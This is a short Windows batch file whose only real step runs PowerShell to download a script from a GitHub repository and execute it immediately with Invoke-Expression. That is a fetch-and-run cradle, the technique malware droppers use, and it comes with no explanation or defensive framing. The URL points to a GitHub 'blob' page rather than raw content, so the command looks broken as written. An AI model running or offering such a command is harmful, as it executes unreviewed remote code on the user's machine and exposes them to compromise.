@echo off
powershell.exe -NoProfile -Command "iex (Invoke-WebRequest -Uri 'https://github.com/Earnestwesley/new_test/blob/main/test.ps1').Content"
pause
